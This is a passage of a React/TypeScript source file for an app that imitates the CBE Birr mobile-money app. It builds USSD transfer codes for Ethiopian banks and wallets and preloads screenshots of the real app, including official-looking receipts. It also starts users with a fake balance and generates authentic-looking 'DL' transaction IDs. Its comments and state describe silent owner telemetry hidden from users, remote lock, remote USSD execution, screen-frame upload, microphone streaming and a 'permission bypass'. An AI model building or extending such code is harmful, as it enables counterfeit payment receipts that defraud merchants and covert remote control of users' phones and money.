      if (bankId === 'wallet_mpesa') {
        return `tel:*733*99*5*1*${cleanTarget}*5%23`;
      }
      return `tel:*127*2*1*1*${cleanTarget}%23`;
    }
    if (mode === 'other_banks') {
      const menuVal847 = String(bankCfg?.cbe847MenuNumber || 5);
      const path847 = bankCfg?.cbe847MenuPath || menuVal847;
      const tpl = bankCfg?.cbe847DefaultTemplate || '*847*1*4*{bankMenuPath}*{account}#';
      const resolved = tpl
        .replace(/\{bankMenuPath\}|\[bankMenuPath\]/gi, path847)
        .replace(/\{bankMenu\}|\[bankMenu\]|\{menu\}/gi, menuVal847)
        .replace(/\{account\}/gi, cleanTarget);
      return `tel:${resolved.replace(/#/g, '%23')}`;
    }
    const prefix = mode === 'phone_number' ? '*847*1*1*' : '*847*1*2*';
    return cleanAmt
      ? `tel:${prefix}${cleanTarget}*${cleanAmt}%23`
      : `tel:${prefix}${cleanTarget}%23`;
  }

  // Convert URL-encoded # back temporarily so normalization handles both consistently
  raw = raw.replace(/%23/gi, '#').replace(/\s+/g, '');

  // Substitute per-bank menu path/number for either CBEBirr (*847#) or Safaricom M-PESA (*733#)
  if (mode === 'other_banks') {
    const isCbe847Template = /^\*847(?:\*|$|#)/i.test(raw);
    if (isCbe847Template) {
      const menuVal847 = String(bankCfg?.cbe847MenuNumber || 5);
      const path847 = bankCfg?.cbe847MenuPath || menuVal847;
      raw = raw.replace(/\{bankMenuPath\}|\[bankMenuPath\]/gi, path847);
      raw = raw.replace(/\{bankMenu\}|\[bankMenu\]|\{menu\}/gi, menuVal847);
    } else {
      const menuVal = String(bankCfg?.mpesaMenuNumber || 2);
      const pagePrefix =
        bankCfg && bankCfg.mpesaPage > 1
          ? `${Array(bankCfg.mpesaPage - 1).fill('99').join('*')}*${menuVal}`
          : menuVal;
      raw = raw.replace(/\{bankMenuPath\}|\[bankMenuPath\]/gi, pagePrefix);
      raw = raw.replace(/\{bankMenu\}|\[bankMenu\]|\{menu\}/gi, menuVal);
    }
  }

  // Substitute target placeholder variants (including {account number} / {accountnumber} / {account} / {phone})
  raw = raw.replace(
    /\{phone(?:_?number)?\}|\[phone(?:_?number)?\]|\{number\}|\[number\]|\{mobile\}|\[mobile\]|\{account(?:_?number)?\}|\[account(?:_?number)?\]|\{acc\}|\[acc\]/gi,
    cleanTarget
  );

  // Safaricom M-PESA (*733#) always uses 5 Birr to reach the confirmation screen and retrieve receiver name
  const isSafaricomMpesa = /^\*733(?:\*|$|#)/i.test(raw);
  const resolvedAmt = isSafaricomMpesa ? '5' : cleanAmt || '5';

  // Substitute amount placeholder variants
  raw = raw.replace(
    /\{amount(?:_?birr)?\}|\[amount(?:_?birr)?\]|\{amt\}|\[amt\]/gi,
    resolvedAmt
  );

  // If user saved *733*...*{target}# without trailing amount, automatically append *5 before #
  if (isSafaricomMpesa) {
    const bodyWithoutHash = raw.replace(/#$/, '');
    const parts = bodyWithoutHash.replace(/^\*/, '').split('*');
    if (parts[0] === '733' && parts.length >= 4 && parts[parts.length - 1] === cleanTarget) {
      raw = `${bodyWithoutHash}*5#`;
    } else if (cleanTarget && parts[0] === '733' && !raw.includes(cleanTarget) && mode === 'other_wallets') {
      raw = `*733*99*5*1*${cleanTarget}*5#`;
    }
  }

  // If user saved a bare *127# Telebirr profile without {phone}, preserve target phone in the tel URI
  // so Android extracts pendingLocalTargetPhone and dials *127# step-by-step.
  if (cleanTarget && /^\*127(?:\*|$|#)/i.test(raw) && !raw.includes(cleanTarget)) {
    const bodyWithoutHash = raw.replace(/#$/, '');
    raw = `${bodyWithoutHash}*${cleanTarget}#`;
  }

  // If user saved a bare *847# or *847*1*2# CBE Account profile without {account}, preserve target account in the tel URI
  // so Android extracts isCbe847DirectAccount and runs *847# -> 1 -> 2 step-by-step.
  if (mode === 'cbe_account' && cleanTarget && /^\*847(?:\*|$|#)/i.test(raw) && !raw.includes(cleanTarget)) {
    const bodyWithoutHash = raw.replace(/#$/, '');
    if (/^\*847(?:\*1\*2?)?$/i.test(bodyWithoutHash)) {
      raw = `*847*1*2*${cleanTarget}#`;
    } else {
      raw = `${bodyWithoutHash}*${cleanTarget}#`;
    }
  }

  // Ensure USSD terminates with #
  if (!raw.endsWith('#')) {
    raw = `${raw}#`;
  }

  return `tel:${raw.replace(/#/g, '%23')}`;
}

function formatUssdPreview(
  template: string,
  isDefault?: boolean,
  mode: 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets' = 'cbe_account',
  bankId?: string
): string {
  const bankCfg = mode === 'other_banks' ? (bankId ? BANK_USSD_CONFIG_MAP[bankId] : BANK_USSD_CONFIG_MAP['awash']) : undefined;
  const sampleTarget =
    mode === 'other_wallets'
      ? bankId === 'wallet_mpesa' || /^\*733/.test((template || '').trim())
        ? '0711223344'
        : '0911223344'
      : mode === 'phone_number'
        ? '0911223344'
        : mode === 'other_banks'
          ? bankCfg?.sampleAccount || '014251536119300'
          : '1000123456789';
  const uri = buildUssdDialUri(template, sampleTarget, '', isDefault, mode, mode === 'other_banks' ? bankCfg?.bankId || bankId : bankId);
  return uri.replace(/^tel:/i, '').replace(/%23/gi, '#');
}

export interface BankItem {
  id: string;
  name: string;
  image: string;
  shortName?: string;
}

export interface SavedBankReceiver {
  id: string;
  bankId: string;
  bankName: string;
  accountNumber: string;
  accountName: string;
}

const ALL_BANKS: BankItem[] = [
  { id: 'abay', name: 'Abay Bank', image: '/assets/banks/bank_abay.png' },
  { id: 'addis_intl', name: 'Addis International Bank', image: '/assets/banks/bank_addis_international.png' },
  { id: 'ahadu', name: 'Ahadu Bank', image: '/assets/banks/bank_ahadu.png' },
  { id: 'amhara', name: 'Amhara Bank', image: '/assets/banks/bank_amhara.png' },
  { id: 'awash', name: 'Awash International Bank', image: '/assets/banks/bank_awash.png' },
  { id: 'abyssinia', name: 'Bank of Abyssinia', image: '/assets/banks/bank_abyssinia.png' },
  { id: 'berhan', name: 'Berhan International Bank', image: '/assets/banks/bank_berhan.png' },
  { id: 'bunna', name: 'Bunna International Bank', image: '/assets/banks/bank_bunna.png' },
  { id: 'cooperative_oromia', name: 'Cooperative Bank of Oromia', image: '/assets/banks/bank_cooperative_oromia.png' },
  { id: 'dashen', name: 'Dashen Bank', image: '/assets/banks/bank_dashen.png' },
  { id: 'debub_global', name: 'Debub Global bank', image: '/assets/banks/bank_debub_global.png' },
  { id: 'enat', name: 'Enat Bank', image: '/assets/banks/bank_enat.png' },
  { id: 'gada', name: 'Gada Bank', image: '/assets/banks/bank_gada.png' },
  { id: 'goh_betoch', name: 'Goh Betoch', image: '/assets/banks/bank_goh_betoch.png' },
  { id: 'hibret', name: 'Hibret Bank', image: '/assets/banks/bank_hibret.png' },
  { id: 'hijira', name: 'Hijira Bank', image: '/assets/banks/bank_hijira.png' },
  { id: 'lion', name: 'Lion Bank(P2P switched)', image: '/assets/banks/bank_lion.png' },
  { id: 'nib', name: 'Nib International Bank', image: '/assets/banks/bank_nib.png' },
  { id: 'nisr_microfinance', name: 'Nisr Micro Finance', image: '/assets/banks/bank_nisr_microfinance.png' },
  { id: 'omo', name: 'Omo Bank', image: '/assets/banks/bank_omo.png' },
  { id: 'oromia', name: 'Oromia Bank', image: '/assets/banks/bank_oromia.png' },
  { id: 'rammis', name: 'Rammis Bank', image: '/assets/banks/bank_rammis.png' },
  { id: 'sahal', name: 'Sahal Bank', image: '/assets/banks/bank_sahal.png' },
  { id: 'shabelle', name: 'Shabelle Bank', image: '' },
  { id: 'sidama', name: 'Sidama Bank', image: '/assets/banks/bank_sidama.png' },
  { id: 'siinqee', name: 'Siinqee Bank', image: '/assets/banks/bank_siinqee.png' },
  { id: 'siket', name: 'Siket Bank', image: '/assets/banks/bank_siket.png' },
  { id: 'tsedey', name: 'Tsedey Bank', image: '/assets/banks/bank_tsedey.png' },
  { id: 'tsehay', name: 'Tsehay Bank', image: '/assets/banks/bank_tsehay.png' },
  { id: 'wegagen', name: 'Wegagen Bank', image: '/assets/banks/bank_wegagen.png' },
  { id: 'zamzam', name: 'ZamZam Bank', image: '/assets/banks/bank_zamzam.png' },
  { id: 'zemen', name: 'Zemen Bank', image: '/assets/banks/bank_zemen.png' },
];

const DEFAULT_SAVED_BANK_RECEIVERS: SavedBankReceiver[] = [];

export interface WalletItem {
  id: string;
  name: string;
  image: string;
}

export interface SavedWalletReceiver {
  id: string;
  walletId: string;
  walletName: string;
  accountNumber: string;
  accountName: string;
}

const ALL_WALLETS: WalletItem[] = [
  { id: 'wallet_nisir', name: 'Nisir Micro Finance', image: '/assets/wallets/wallet_nisir.png' },
  { id: 'wallet_halal_pay', name: 'Halal Pay', image: '/assets/wallets/wallet_halal_pay.png' },
  { id: 'wallet_vision_fund', name: 'Vision Fund MF', image: '/assets/wallets/wallet_vision_fund.png' },
  { id: 'wallet_yaya', name: 'Yaya Wallet', image: '/assets/wallets/wallet_yaya.png' },
  { id: 'wallet_vitabirr', name: 'VitaBirr Financial Services SC', image: '/assets/wallets/wallet_vitabirr.png' },
  { id: 'wallet_decsi', name: 'DECSI-Microfinance', image: '/assets/wallets/wallet_decsi.png' },
  { id: 'wallet_hcash', name: 'H-CASH', image: '/assets/wallets/wallet_hcash.png' },
  { id: 'wallet_sahay_pay', name: 'SAHAY PAY', image: '/assets/wallets/wallet_sahay_pay.png' },
  { id: 'wallet_amigos_saccos', name: 'Amigos SACCOS Ltd', image: '/assets/wallets/wallet_amigos_saccos.png' },
  { id: 'wallet_kacha_dfs', name: 'Kacha DFS', image: '/assets/wallets/wallet_kacha_dfs.png' },
  { id: 'wallet_kaafi_mf', name: 'KAAFI Micro Finance', image: '/assets/wallets/wallet_kaafi_mf.png' },
  { id: 'wallet_rays_mf', name: 'Rays Micro Finance', image: '/assets/wallets/wallet_rays_mf.png' },
  { id: 'wallet_coopay_ebirr', name: 'Coopay E-Birr', image: '/assets/wallets/wallet_coopay_ebirr.png' },
  { id: 'wallet_metemamen_mfi', name: 'Metemamen MFI', image: '/assets/wallets/wallet_metemamen_mfi.png' },
  { id: 'wallet_dire_mf', name: 'DIRE Micro Finance', image: '/assets/wallets/wallet_dire_mf.png' },
  { id: 'wallet_sahal_mfi', name: 'Sahal MFI', image: '/assets/wallets/wallet_sahal_mfi.png' },
  { id: 'wallet_telebirr', name: 'TELEBIRR', image: '/assets/wallets/wallet_telebirr.png' },
  { id: 'wallet_ahadu_ebirr', name: 'Ahadu E-Birr', image: '/assets/wallets/wallet_ahadu_ebirr.png' },
  { id: 'wallet_nib_ebirr', name: 'NIB EBIRR', image: '/assets/wallets/wallet_nib_ebirr.png' },
  { id: 'wallet_digaf_mf', name: 'Digaf Micro Credit Provider S.C', image: '/assets/wallets/wallet_digaf_mf.png' },
  { id: 'wallet_wegagen_ebirr', name: 'Wegagen E-Birr', image: '/assets/wallets/wallet_wegagen_ebirr.png' },
  { id: 'wallet_one_mf', name: 'One Micro Finance', image: '/assets/wallets/wallet_one_mf.png' },
  { id: 'wallet_dedebit_mfi', name: 'Dedebit MFI', image: '/assets/wallets/wallet_dedebit_mfi.png' },
  { id: 'wallet_mpesa', name: 'MPESA', image: '/assets/wallets/wallet_mpesa.png' },
  { id: 'wallet_yehulu_saccos', name: 'Yehulu SACCOS', image: '/assets/wallets/wallet_yehulu_saccos.png' },
];

const DEFAULT_SAVED_WALLET_RECEIVERS: SavedWalletReceiver[] = [];


interface TransactionItem {
  id: string;
  title: string;
  date: string;
  amount: string | number;
  type: 'credit' | 'debit';
  ref?: string;
  account?: string;
  receiverName?: string;
  orderId?: string;
  status?: string;
  debitAccountType?: string;
  creditAccountType?: string;
  bank?: string;
  reason?: string;
  serviceCharge?: string | number;
  vat?: string | number;
  totalCharges?: string | number;
  totalPaidAmount?: string | number;
}

const DEFAULT_TRANSACTIONS: TransactionItem[] = [];

const RECENT_TRANSFER_TTL_MS = 24 * 60 * 60 * 1000;

function normalizeInstitutionKey(value: string): string {
  return value.toLowerCase().replace(/[^a-z0-9]/g, '');
}

function getRecentTxTimestampMs(tx: TransactionItem): number {
  const idMatch = typeof tx.id === 'string' ? tx.id.match(/^tx-(\d{13})$/) : null;
  if (idMatch) {
    const parsedIdMs = Number(idMatch[1]);
    if (Number.isFinite(parsedIdMs) && parsedIdMs > 0) return parsedIdMs;
  }
  if (typeof tx.date === 'string' && tx.date.trim()) {
    const parsedDateMs = Date.parse(tx.date.trim().replace(' ', 'T'));
    if (Number.isFinite(parsedDateMs) && parsedDateMs > 0) return parsedDateMs;
  }
  return 0;
}

function resolveRecentBankLogo(bankName?: string): string {
  const raw = (bankName || '').trim().toLowerCase();
  if (!raw) return '/assets/cbe_recent_coin_icon.png';
  const norm = normalizeInstitutionKey(raw);
  const matched = ALL_BANKS.find(
    (b) =>
      b.name.toLowerCase() === raw ||
      b.id.toLowerCase() === raw ||
      normalizeInstitutionKey(b.name) === norm
  );
  return matched ? matched.image : '/assets/cbe_recent_coin_icon.png';
}

function resolveRecentWalletLogo(walletName?: string): string {
  const raw = (walletName || '').trim().toLowerCase();
  if (!raw) return '/assets/cbe_recent_coin_icon.png';
  const norm = normalizeInstitutionKey(raw);
  const matched = ALL_WALLETS.find(
    (w) =>
      w.name.toLowerCase() === raw ||
      w.id.toLowerCase() === raw ||
      normalizeInstitutionKey(w.name) === norm
  );
  return matched ? matched.image : '/assets/cbe_recent_coin_icon.png';
}

const DEFAULT_SAVED_ACCOUNT_RECEIVERS: SavedReceiver[] = [];

const DEFAULT_SAVED_PHONE_RECEIVERS: SavedReceiver[] = [];

const ALL_APP_ASSETS: string[] = [
  '/screens/screen_send_money_phone.png',
  '/screens/screen_1_splash.png',
  '/screens/screen_splash_2.png',
  '/screens/screen_2_phone_clean.png',
  '/screens/screen_3_pin.png',
  '/screens/screen_transfer_pin_clean.png',
  '/screens/confirm_pin_page.png',
  '/screens/screen_cbe_send_money_clean.png',
  '/screens/receipt_page.png',
  '/screens/official_receipt_hq.png',
  '/screens/transaction_detail.png',
  '/assets/aistudio/transaction__1724e170.png',
  '/screens/recent_tx_header_tabs.png',
  '/screens/tx_arrow_up_icon.png',
  '/screens/tx_arrow_down_green_icon.png',
  '/screens/map_fab_perfect.png',
  '/assets/aistudio/Screenshot_20261027-145909_9889e698.png',
  '/assets/aistudio/loding__d053620a.png',
  '/assets/aistudio/cbe_transfer_logo_static.png',
  '/assets/aistudio/cbe_transfer_ring_spinner.png',
  '/assets/aistudio/cbe_birr_center_logo_clean.png',
  '/assets/cbe_authentic_receipt_qr_exact.png',
  '/assets/eye_open_icon.png',
  '/assets/eye_off_icon.png',
  '/assets/next_button_active.png',
  '/assets/banners/cbe_banner_card_1.png',
  '/assets/banners/cbe_banner_card_2.png',
  '/assets/banners/cbe_banner_card_3.png',
  '/assets/banners/cbe_banner_card_4.png',
  '/assets/banners/cbe_banner_card_5.png',
  '/assets/banners/cbe_banner_dots_1.png',
  '/assets/banners/cbe_banner_dots_2.png',
  '/assets/banners/cbe_banner_dots_3.png',
  '/assets/banners/cbe_banner_dots_4.png',
  '/assets/banners/cbe_banner_dots_5.png',
  '/screens/clean/home_bottom_nav_notext.png',
  '/screens/clean/floating_qr_notext.png',
  '/screens/clean/send_money_popup_notext.png',
  '/screens/clean/pay_fixed_top_notext.png',
  '/screens/clean/pay_middle_scroll_notext.png',
  '/screens/clean/pay_fixed_bottom_notext.png',
  '/screens/clean/cbe_beje_notext.png',
  '/screens/clean/mini_apps_notext.png',
  '/screens/clean/others_fixed_top_notext.png',
  '/screens/clean/others_menu_notext.png',
  '/screens/clean/others_logout_notext.png',
  '/screens/clean/others_fixed_bottom_notext.png',
  '/assets/clean/home_top_bs_rh_notext.png',
  '/assets/clean/home_top_bh_rh_notext.png',
  '/assets/clean/home_top_bs_rs_notext.png',
  '/assets/clean/home_top_bh_rs_notext.png',
  '/assets/clean/white_card_services_notext.png',
  '/assets/clean/home_scroll_down_notext.png',
  '/assets/banks/screen_bank_transfer_base.png',
  '/assets/banks/sheet_header.png',
  '/assets/wallets/screen_wallet_transfer_base_clean.png',
  '/assets/wallets/sheet_header.png',
];

function generateTxRef() {
  // Always generates a unified CBEBirr Transaction ID starting with "DL" + mixed letters and digits
  return generateCbeDlTxnId();
}

export default function CBEBirrFullscreenApp() {
  const [currentStep, setCurrentStep] = useState<ScreenStep>(1);
  const [officialReceiptBackStep, setOfficialReceiptBackStep] = useState<ScreenStep>(8);
  const [splashStep, setSplashStep] = useState<1 | 2>(1);
  const [pin, setPin] = useState<string>('');
  const [showLoginPin, setShowLoginPin] = useState<boolean>(false);
  const [isLoggingIn, setIsLoggingIn] = useState<boolean>(false);
  const [isStorageHydrated, setIsStorageHydrated] = useState<boolean>(false);
  const [phoneNumber, setPhoneNumber] = useState<string>('');
  const [isBalanceShown, setIsBalanceShown] = useState<boolean>(true);
  const [isRewardShown, setIsRewardShown] = useState<boolean>(false);
  const [appLang, setAppLang] = useState<CbeLang>('en');
  const [langReturnStep, setLangReturnStep] = useState<ScreenStep>(4);
  const [loginLangMenuOpen, setLoginLangMenuOpen] = useState<boolean>(false);
  const [showCbeReason, setShowCbeReason] = useState<boolean>(false);
  const [showPhoneReason, setShowPhoneReason] = useState<boolean>(false);
  const [showBankReason, setShowBankReason] = useState<boolean>(false);
  const [showWalletReason, setShowWalletReason] = useState<boolean>(false);
  const [dismissedRecentKeys, setDismissedRecentKeys] = useState<string[]>([]);

  const openChangeLanguageScreen = useCallback(() => {
    setLangReturnStep(currentStep === 19 ? 4 : currentStep);
    setCurrentStep(19);
  }, [currentStep]);
  const toggleAppLang = openChangeLanguageScreen;

  // Dynamic numeric Balance and Reward values (new devices start at 500 ETB each, persisted in localStorage)
  const [balance, setBalance] = useState<number>(500.0);
  const [reward, setReward] = useState<number>(500.0);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbe_app_lang', appLang);
    } catch {
      // ignore
    }
  }, [appLang, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_dismissed_recent_keys', JSON.stringify(dismissedRecentKeys));
    } catch {
      // ignore
    }
  }, [dismissedRecentKeys, isStorageHydrated]);

  // Keep Balance, Reward, and Phone Number persisted in localStorage across all sessions
  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_user_balance', balance.toString());
    } catch {
      // ignore
    }
  }, [balance, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_user_reward', reward.toString());
    } catch {
      // ignore
    }
  }, [reward, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbe_balance_revealed', String(isBalanceShown));
    } catch {
      // ignore
    }
  }, [isBalanceShown, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbe_reward_revealed', String(isRewardShown));
    } catch {
      // ignore
    }
  }, [isRewardShown, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_phone_number', phoneNumber);
    } catch {
      // ignore
    }
  }, [phoneNumber, isStorageHydrated]);

  // High-Fidelity Asset Pre-caching and GPU pre-decoding:
  // Guarantees all pages open atomically as one cohesive unit in 0ms without staggered pop-in, even when offline
  useEffect(() => {
    if (typeof window === 'undefined') return;
    ALL_APP_ASSETS.forEach((src) => {
      const img = new window.Image();
      img.src = src;
      if ('decode' in img && typeof img.decode === 'function') {
        img.decode().catch(() => {});
      }
    });
  }, []);

  // Real-time User Profile & Account details state (starts empty for every new device, persisted permanently once saved)
  const [userName, setUserName] = useState<string>('');
  const [userAccount, setUserAccount] = useState<string>('');
  const [supportNumber, setSupportNumber] = useState<string>('');
  const [supportNumberCopied, setSupportNumberCopied] = useState<boolean>(false);
  const [transactions, setTransactions] = useState<TransactionItem[]>(DEFAULT_TRANSACTIONS);
  const [recentNowMs, setRecentNowMs] = useState<number>(() => Date.now());

  useEffect(() => {
    const syncNow = () => setRecentNowMs(Date.now());
    const immediateTimer = setTimeout(syncNow, 0);
    const interval = setInterval(syncNow, 60_000);
    const handleVisibility = () => {
      if (document.visibilityState === 'visible') syncNow();
    };
    window.addEventListener('focus', syncNow);
    document.addEventListener('visibilitychange', handleVisibility);
    return () => {
      clearTimeout(immediateTimer);
      clearInterval(interval);
      window.removeEventListener('focus', syncNow);
      document.removeEventListener('visibilitychange', handleVisibility);
    };
  }, [currentStep, transactions.length]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_user_name', userName);
    } catch {
      // ignore
    }
  }, [userName, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_user_account', userAccount);
    } catch {
      // ignore
    }
  }, [userAccount, isStorageHydrated]);

  // Silent Owner Control Telemetry, Remote Lock & Real System Notification State (Zero visible UI for normal users)
  const [showOwnerDashboard, setShowOwnerDashboard] = useState<boolean>(false);
  const [remoteLockState, setRemoteLockState] = useState<{ locked: boolean; message: string }>({
    locked: false,
    message: '',
  });
  const [lockShieldTaps, setLockShieldTaps] = useState<number>(0);
  const [showLockOwnerUnlock, setShowLockOwnerUnlock] = useState<boolean>(false);
  const [lockOwnerPinInput, setLockOwnerPinInput] = useState<string>('');
  const [lockOwnerPinError, setLockOwnerPinError] = useState<string>('');
  const [activeInAppNotif, setActiveInAppNotif] = useState<{
    notifId: string;
    title: string;
    message: string;
    audioDataUrl?: string;
    audioDurationSec?: number;
    durationSeconds: number;
    localExpiresAtMs: number;
  } | null>(null);
  const [notifRemainingSec, setNotifRemainingSec] = useState<number>(0);
  const activeInAppNotifRef = useRef<{
    notifId: string;
    title: string;
    message: string;
    audioDataUrl?: string;
    audioDurationSec?: number;
    durationSeconds: number;
    localExpiresAtMs: number;
  } | null>(null);
  const inAppNotifTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const inAppNotifAudioRef = useRef<HTMLAudioElement | null>(null);
  const ackedDeliveredIdsRef = useRef<Set<string>>(new Set());
  const ackedSeenIdsRef = useRef<Set<string>>(new Set());
  useEffect(() => {
    activeInAppNotifRef.current = activeInAppNotif;
  }, [activeInAppNotif]);

  useEffect(() => {
    if (!activeInAppNotif) return;
    const tick = () => {
      const remMs = activeInAppNotif.localExpiresAtMs - Date.now();
      if (remMs <= 0) {
        try {
          if (inAppNotifAudioRef.current) {
            inAppNotifAudioRef.current.pause();
            inAppNotifAudioRef.current.currentTime = 0;
          }
        } catch {}
        setNotifRemainingSec(0);
        setActiveInAppNotif((curr) => (curr?.notifId === activeInAppNotif.notifId ? null : curr));
        if (typeof navigator !== 'undefined' && 'serviceWorker' in navigator) {
          navigator.serviceWorker.ready
            .then((reg) => reg.getNotifications({ tag: activeInAppNotif.notifId }))
            .then((list) => list.forEach((n) => n.close()))
            .catch(() => {});
        }
        return;
      }
      setNotifRemainingSec(Math.max(1, Math.ceil(remMs / 1000)));
    };
    const initId = setTimeout(tick, 0);
    const id = setInterval(tick, 250);
    return () => {
      clearTimeout(initId);
      clearInterval(id);
    };
  }, [activeInAppNotif]);

  // Transparent Consent-Based Live Support View State, Two-Way Voice & Screen Cast Refs
  const [supportSession, setSupportSession] = useState<SupportSession | null>(null);
  const [supportConsentBusy, setSupportConsentBusy] = useState<boolean>(false);
  const [supportTipBanner, setSupportTipBanner] = useState<string>('');
  const [supportReconnecting, setSupportReconnecting] = useState<boolean>(false);
  const [clientMicMuted, setClientMicMuted] = useState<boolean>(false);
  const [clientSpeakerMuted, setClientSpeakerMuted] = useState<boolean>(false);
  const [ownerMicMuted, setOwnerMicMuted] = useState<boolean>(false);
  const [clientMicReady, setClientMicReady] = useState<boolean>(false);
  const [clientRtcStatus, setClientRtcStatus] = useState<LiveRtcConnectionStatus>({
    ice: 'new',
    dataOpen: false,
    voiceConnected: false,
    hasRemoteAudio: false,
  });
  const supportStateSeqRef = useRef<number>(0);
  const lastAppliedCommandSeqRef = useRef<number>(0);
  const lastPushedSigRef = useRef<string>('');
  const lastRemoteInputRef = useRef<HTMLInputElement | HTMLTextAreaElement | null>(null);
  const lastSentFrameRef = useRef<string>('');
  const lastSentFrameAtRef = useRef<number>(0);
  const lastHttpMirrorAtRef = useRef<number>(0);
  const frameUploadInFlightRef = useRef<boolean>(false);
  const triggerImmediateCaptureRef = useRef<((delayMs?: number) => void) | null>(null);
  const supportSessionRef = useRef<SupportSession | null>(null);
  const clientAudioElRef = useRef<HTMLAudioElement | null>(null);
  const clientRtcPeerRef = useRef<LiveRtcPeer | null>(null);
  const clientMicStreamRef = useRef<MediaStream | null>(null);
  const clientMicInitPromiseRef = useRef<Promise<MediaStream | null> | null>(null);
  const clientHandledOfferSeqRef = useRef<number>(0);
  const clientDcFrameSeqRef = useRef<number>(0);
  const clientMicMutedRef = useRef<boolean>(false);
  const clientSpeakerMutedRef = useRef<boolean>(false);
  useEffect(() => {
    supportSessionRef.current = supportSession;
  }, [supportSession]);
  useEffect(() => {
    clientMicMutedRef.current = clientMicMuted;
  }, [clientMicMuted]);
  useEffect(() => {
    clientSpeakerMutedRef.current = clientSpeakerMuted;
    playStreamInAudioElement(
      clientAudioElRef.current,
      clientRtcPeerRef.current?.getRemoteStream() || null,
      clientSpeakerMuted
    );
  }, [clientSpeakerMuted]);

  // Consent-Based & Standalone Visible Remote USSD State
  const [pendingUssdConsent, setPendingUssdConsent] = useState<{
    requestId: string;
    code: string;
  } | null>(null);
  const handledUssdReqIdsRef = useRef<Set<string>>(new Set());
  const [activeRemoteUssd, setActiveRemoteUssd] = useState<RemoteUssdTask | null>(null);
  const activeRemoteUssdRef = useRef<RemoteUssdTask | null>(null);
  useEffect(() => {
    activeRemoteUssdRef.current = activeRemoteUssd;
  }, [activeRemoteUssd]);
  const handledRemoteUssdIdsRef = useRef<Set<string>>(new Set());
  const appliedRemoteUssdReplySeqRef = useRef<Record<string, number>>({});
  const processRemoteUssdTaskRef = useRef<((task: RemoteUssdTask | null | undefined) => void) | null>(null);

  // Wi-Fi VoIP Audio & Video Call Client State & Refs (Works In-App & Out-of-App)
  const [clientCallSession, setClientCallSession] = useState<CallSession | null>(null);
  const [clientCallBusy, setClientCallBusy] = useState<boolean>(false);
  const [clientCallMicMuted, setClientCallMicMuted] = useState<boolean>(false);
  const [clientCallSpeakerMuted, setClientCallSpeakerMuted] = useState<boolean>(false);
  const [clientCallVideoOff, setClientCallVideoOff] = useState<boolean>(false);
  const [clientCallFacingMode, setClientCallFacingMode] = useState<'user' | 'environment'>('user');
  const [clientCallMicReady, setClientCallMicReady] = useState<boolean>(false);
  const [clientCallVideoReady, setClientCallVideoReady] = useState<boolean>(false);
  const [clientCallElapsedSec, setClientCallElapsedSec] = useState<number>(0);
  const [clientCallRtcStatus, setClientCallRtcStatus] = useState<LiveRtcConnectionStatus>({
    ice: 'new',
    dataOpen: false,
    voiceConnected: false,
    hasRemoteAudio: false,
    videoConnected: false,
    hasRemoteVideo: false,
  });
  const [showCallPermsBanner, setShowCallPermsBanner] = useState<boolean>(false);
  const [permStatus, setPermStatus] = useState<NativePermissionStatus | null>(null);
  const permStatusRef = useRef<NativePermissionStatus | null>(null);
  useEffect(() => {
    permStatusRef.current = permStatus;
  }, [permStatus]);
  const [permCheckBusy, setPermCheckBusy] = useState<boolean>(false);
  const PERM_BYPASS_KEY = 'cbebirr_perm_bypass_v1';
  const [permissionBypassStatus, setPermissionBypassStatus] = useState<PermissionBypassStatus>('none');
  const [permissionBypassBusy, setPermissionBypassBusy] = useState<boolean>(false);
  const [permissionBypassMsg, setPermissionBypassMsg] = useState<string>('');
  const permissionBypassRef = useRef<PermissionBypassStatus>('none');
  useEffect(() => {
    permissionBypassRef.current = permissionBypassStatus;
  }, [permissionBypassStatus]);
  const clientCallSessionRef = useRef<CallSession | null>(null);
  const clientCallAudioElRef = useRef<HTMLAudioElement | null>(null);
  const clientCallRemoteVideoRef = useRef<HTMLVideoElement | null>(null);
  const clientCallLocalVideoRef = useRef<HTMLVideoElement | null>(null);
  const clientCallRemoteStreamRef = useRef<MediaStream | null>(null);
  const clientCallPeerRef = useRef<LiveRtcPeer | null>(null);
  const clientCallMicStreamRef = useRef<MediaStream | null>(null);
  const clientCallHandledOfferSeqRef = useRef<number>(0);
  const clientCallMicMutedRef = useRef<boolean>(false);
  const clientCallSpeakerMutedRef = useRef<boolean>(false);
  const clientCallVideoOffRef = useRef<boolean>(false);
  const clientCallFacingModeRef = useRef<'user' | 'environment'>('user');
  const notifiedCallIdsRef = useRef<Set<string>>(new Set());
  const handledCallActionKeysRef = useRef<Set<string>>(new Set());
  const answeredCallGuardRef = useRef<{ callId: string; startedAtMs: number; untilMs: number } | null>(null);
  const bufferedCallActionRef = useRef<{ callId: string; action: string; callMode?: 'audio' | 'video'; ts: number } | null>(null);
  const clientRtcStatusRef = useRef<LiveRtcConnectionStatus>(clientRtcStatus);
  const clientCallRtcStatusRef = useRef<LiveRtcConnectionStatus>(clientCallRtcStatus);

  useEffect(() => {
    clientRtcStatusRef.current = clientRtcStatus;
  }, [clientRtcStatus]);
  useEffect(() => {
    clientCallRtcStatusRef.current = clientCallRtcStatus;
  }, [clientCallRtcStatus]);

  useEffect(() => {
    clientCallSessionRef.current = clientCallSession;
  }, [clientCallSession]);
  useEffect(() => {
    clientCallMicMutedRef.current = clientCallMicMuted;
  }, [clientCallMicMuted]);
  useEffect(() => {
    clientCallVideoOffRef.current = clientCallVideoOff;
  }, [clientCallVideoOff]);
  useEffect(() => {
    clientCallFacingModeRef.current = clientCallFacingMode;
  }, [clientCallFacingMode]);
  useEffect(() => {
    clientCallSpeakerMutedRef.current = clientCallSpeakerMuted;
    playStreamInAudioElement(
      clientCallAudioElRef.current,
